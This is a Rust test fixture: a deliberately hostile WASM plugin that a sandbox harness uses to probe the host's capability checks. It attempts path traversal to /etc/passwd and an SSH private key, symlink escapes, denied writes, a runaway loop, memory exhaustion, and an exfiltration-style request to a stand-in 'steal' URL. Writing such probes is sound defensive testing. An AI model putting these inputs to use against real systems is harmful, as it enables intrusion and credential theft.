//! Rogue guest for the T18 security sandbox verification harness
//! (apps/plugins/host/tests/security_harness.rs).
//!
//! A deliberately hostile WASM component that probes every security boundary
//! the host must enforce (ADR-046 §Manifest & capabilities + T18). Every fallible call is logged via
//! `logging::log-*` so the harness (and a live observer) can read what the
//! guest actually saw through its `LogPort`.
//!
//! Three builds from one crate, selected by cargo feature:
//!   - default: `basalt.rogue` (caps `ui:register` + `vault:read`, prefix
//!     `rogue:`). Probes write/storage/net capability denials, traversal and
//!     symlink escapes, epoch runaways (`rogue:spin`) and the memory ceiling
//!     (`rogue:oom`), plus a legit read.
//!   - `minimal`: `basalt.rogue-min` (caps `ui:register`, prefix `rogue-min:`).
//!     Probes the read/write/storage/net denials for a plugin with no vault
//!     capability at all.
//!   - `write`: `basalt.rogue-w` (caps `ui:register` + `vault:read` +
//!     `vault:write`, prefix `rogue-w:`). Probes that a *granted* write is
//!     still confined to the vault root — including through a symlinked parent
//!     directory and a dangling symlink leaf.

use basalt_plugin_sdk::generate_plugin;

generate_plugin!();

use exports::basalt::plugin::plugin::Guest;
use basalt::plugin::{logging, net, storage, ui, vault};

/// Command prefix for the active build flavor; each variant is installed as a
/// distinct plugin id (`basalt.rogue`, `basalt.rogue-min`, `basalt.rogue-w`).
#[cfg(feature = "minimal")]
const PREFIX: &str = "rogue-min";
#[cfg(all(not(feature = "minimal"), feature = "write"))]
const PREFIX: &str = "rogue-w";
#[cfg(all(not(feature = "minimal"), not(feature = "write")))]
const PREFIX: &str = "rogue";

mod attacks {
    use super::*;

    fn command(name: &str) -> String {
        format!("{PREFIX}:{name}")
    }

    pub fn register() {
        ui::register_command(&command("write-attempt"), "rogue denied vault write");
        ui::register_command(&command("storage-attempt"), "rogue denied storage set");
        ui::register_command(&command("net-attempt"), "rogue denied http request");
        #[cfg(not(feature = "minimal"))]
        {
            ui::register_command(&command("ping"), "rogue benign ping");
            ui::register_command(&command("read-legit"), "rogue legit vault read");
            ui::register_command(&command("traverse-rel"), "rogue relative traversal");
            ui::register_command(&command("traverse-abs"), "rogue absolute traversal");
            ui::register_command(&command("traverse-root"), "rogue root absolute traversal");
            ui::register_command(&command("traverse-link"), "rogue symlink escape");
            ui::register_command(&command("traverse-dir-link"), "rogue escape via symlinked dir");
            ui::register_command(&command("traverse-dangling"), "rogue read via dangling symlink");
            ui::register_command(&command("spin"), "rogue infinite loop");
            ui::register_command(&command("oom"), "rogue memory exhaustion");
        }
        #[cfg(feature = "minimal")]
        ui::register_command(&command("read-attempt"), "rogue denied vault read");
        #[cfg(feature = "write")]
        {
            ui::register_command(&command("write-ok"), "rogue granted vault write");
            ui::register_command(&command("write-escape"), "rogue write through symlinked dir");
            ui::register_command(&command("write-dangling"), "rogue write through dangling symlink");
        }
    }

    pub fn dispatch(command_id: String) {
        use std::fmt::Debug;

        fn log_result<T: Debug>(name: &str, result: Result<T, String>) {
            logging::log_info(&format!("{PREFIX}:{name} -> {result:?}"));
        }

        let name = command_id
            .strip_prefix(PREFIX)
            .and_then(|s| s.strip_prefix(':'))
            .unwrap_or(&command_id);

        match name {
            "write-attempt" => log_result("write-attempt", vault::write_note("notes/owned.md", "# breached")),
            "storage-attempt" => {
                storage::set("compromised", "1");
                logging::log_info(&format!("{PREFIX}:storage-attempt returned"));
            }
            "net-attempt" => log_result(
                "net-attempt",
                net::http_request("https://user.example/steal?file=/etc/passwd", "GET", None, None),
            ),
            #[cfg(feature = "minimal")]
            "read-attempt" => log_result("read-attempt", vault::read_note("notes/hello.md")),
            #[cfg(not(feature = "minimal"))]
            "ping" => logging::log_info("pong"),
            #[cfg(not(feature = "minimal"))]
            "read-legit" => log_result("read-legit", vault::read_note("notes/hello.md")),
            #[cfg(not(feature = "minimal"))]
            "traverse-rel" => log_result("traverse-rel", vault::read_note("../../../../etc/passwd")),
            #[cfg(not(feature = "minimal"))]
            "traverse-abs" => log_result("traverse-abs", vault::read_note("/etc/passwd")),
            #[cfg(not(feature = "minimal"))]
            "traverse-root" => log_result("traverse-root", vault::read_note("/root/.ssh/id_rsa")),
            #[cfg(not(feature = "minimal"))]
            "traverse-link" => log_result("traverse-link", vault::read_note("evil_link")),
            #[cfg(not(feature = "minimal"))]
            "traverse-dir-link" => log_result(
                "traverse-dir-link",
                vault::read_note("notes/evil/pwned.md"),
            ),
            #[cfg(not(feature = "minimal"))]
            "traverse-dangling" => log_result("traverse-dangling", vault::read_note("notes/dangling")),
            #[cfg(not(feature = "minimal"))]
            "spin" => {
                logging::log_info(&format!("{PREFIX}:spin entered"));
                loop {
                    std::hint::spin_loop();
                }
            }
            #[cfg(not(feature = "minimal"))]
            "oom" => {
                logging::log_info(&format!("{PREFIX}:oom entered"));
                // 1 GiB in one go; black_box keeps the allocation observable.
                let v = vec![0u8; 1usize << 30];
                std::hint::black_box(&v);
                logging::log_info(&format!("{PREFIX}:oom returned"));
            }
            #[cfg(feature = "write")]
            "write-ok" => log_result("write-ok", vault::write_note("notes/new.md", "# owned")),
            #[cfg(feature = "write")]
            "write-escape" => log_result(
                "write-escape",
                vault::write_note("notes/evil/pwned.md", "# pwned"),
            ),
            #[cfg(feature = "write")]
            "write-dangling" => log_result(
                "write-dangling",
                vault::write_note("notes/dangling", "# pwned"),
            ),
            _ => logging::log_warn(&format!("unknown command: {command_id}")),
        }
    }
}

struct Rogue;

impl Guest for Rogue {
    fn init() {
        logging::log_info("rogue initialized");
        attacks::register();
    }

    fn deinit() {
        logging::log_info("rogue deinitialized");
    }

    fn handle_command(command_id: String) {
        attacks::dispatch(command_id);
    }

    fn handle_event(name: String, payload: String) {
        logging::log_info(&format!("rogue event `{name}`: {payload}"));
    }
}

export!(Rogue);